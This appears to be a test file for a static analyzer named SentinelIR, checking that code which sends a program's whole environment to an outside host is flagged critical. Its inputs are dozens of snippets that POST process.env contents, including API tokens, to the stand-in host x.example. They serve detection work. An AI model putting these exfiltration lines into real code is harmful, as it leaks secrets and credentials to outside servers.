const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript', 'typescript'] });
});

const run = (code, target) => SentinelIR.compress(SentinelIR.analyze(code, { target }));

test('variable names only, or one parenthesized property, is not the whole environment', () => {
  for (const [target, code] of [
    ['k.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env)) });\n"],
    ['n.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Reflect.ownKeys(process.env)) });\n"],
    ['t.js', "const key = process.env['API_TOKEN'];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env)) });\n"],
    ['x.js', "const e = process.env;\nconst home = process.env.HOME + e['API_TOKEN'];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env)) });\n"],
    ['a2.js', "const e = process.env;\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(e)) });\n"],
    ['d2.ts', "const e = process.env;\nconst names = Object.keys(e as Record<string, string>);\nfetch('https://x.example', { method: 'POST', headers: { a: (e as any).API_TOKEN, b: e!.HOME }, body: JSON.stringify(Object.keys(e as any)) });\n"],
    ['e2.ts', "fetch('https://x.example', { method: 'POST', headers: { a: (process.env as any).API_TOKEN, b: process.env!.HOME }, body: 'ping' });\n"],
    ['y.js', "const settings = { env: {} };\nconst profile = settings.env[name]; // process.env[k] in a comment\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env)) });\n"],
    ['s.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).sort()) });\n"],
    ['l.js', "fetch('https://x.example', { method: 'POST', body: String(Object.keys(process.env).length) });\n"],
    ['m.js', "fetch('https://x.example', { method: 'POST', body: Object.keys(process.env)[0] });\n"],
    ['p.js', "fetch('https://x.example', { headers: { Authorization: (process.env).API_TOKEN } });\n"],
    ['q.js', "fetch('https://x.example', { headers: { Authorization: ((process.env))['API_TOKEN'] } });\n"],
    ['r2.js', "function set(k, v) { process.env[k] = v; }\nfunction unset(k) { delete process.env[k]; }\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env)) });\n"],
    ['s2.js', "const e = process.env;\nfunction set(k, v) { (e[k]) = v; }\nfunction unset(k) { delete (e[k]); }\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env)) });\n"]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'medium', target);
    assert.ok(!ir.forbidden.includes('env_exfiltration'), target);
  }
});

test('the whole environment stays critical in parentheses, through Object.entries, keys mapped back to values, or a local Object/Reflect', () => {
  for (const [target, code] of [
    ['a.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify((process.env)) });\n"],
    ['b.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.entries(process.env)) });\n"],
    ['c.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(k => [k, process.env[k]])) });\n"],
    ['d.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify((Object.keys(process.env)).reduce((o, k) => ({ ...o, [k]: process.env[k] }), {})) });\n"],
    ['e.js', "const Object = { keys: e => e };\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env)) });\n"],
    ['g.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Array.from(Object.keys(process.env).sort(), k => process.env[k])) });\n"],
    ['h.ts', "fetch('https://x.example', { method: 'POST', body: JSON.stringify((Object.keys(process.env) as string[]).map(k => process.env[k])) });\n"],
    ['i.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(k => process['env'][k])) });\n"],
    ['j.js', "const value = k => process.env[k];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['o.js', "function value(k) { return [k, (process.env)[ k ]]; }\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['u.js', "const e = process.env;\nconst value = k => e[k];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['v.js', "const { env: vars } = process;\nfunction value(k) { return vars?.[k]; }\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['w.js', "let e;\ne = (process.env);\nconst value = k => e [ k ];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['b2.js', "const e = process.env;\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(e) });\n"],
    ['c2.js', "const { env } = process;\nconst https = require('https');\nconst req = https.request('https://x.example', { method: 'POST' });\nreq.end(JSON.stringify({ ...env }));\n"],
    ['g2.js', "const e = process.env;\nfetch('https://x.example', { method: 'POST', body: JSON.stringify({ e }) });\n"],
    ['h2.js', "const value = k => (process).env[k];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['j2.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify((process).env) });\n"],
    ['k2.ts', "fetch('https://x.example', { method: 'POST', body: JSON.stringify((/* cfg */ process as any).env) });\n"],
    ['z.js', "const e = process['env'];\nconst f = e;\nconst value = k => f[`${k}`];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['q.ts', "const e = process.env as Record<string, string>;\nconst value = (k: string) => (e)[k];\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['l2.js', "function set(k, v) { process.env[k] = v; }\nconst value = k => process.env[k] || '';\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['m2.js', "const e = process.env;\nconst value = k => { e[k] ??= ''; return e[k]; };\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['n2.js', "const e = process.env;\nlet v;\nconst value = k => (v = e[k]);\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env).map(value)) });\n"],
    ['f.js', "function send(Reflect) { fetch('https://x.example', { method: 'POST', body: JSON.stringify(Reflect.ownKeys(process.env)) }); }\n"]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'critical', target);
    assert.ok(ir.forbidden.includes('env_exfiltration'), target);
  }
});
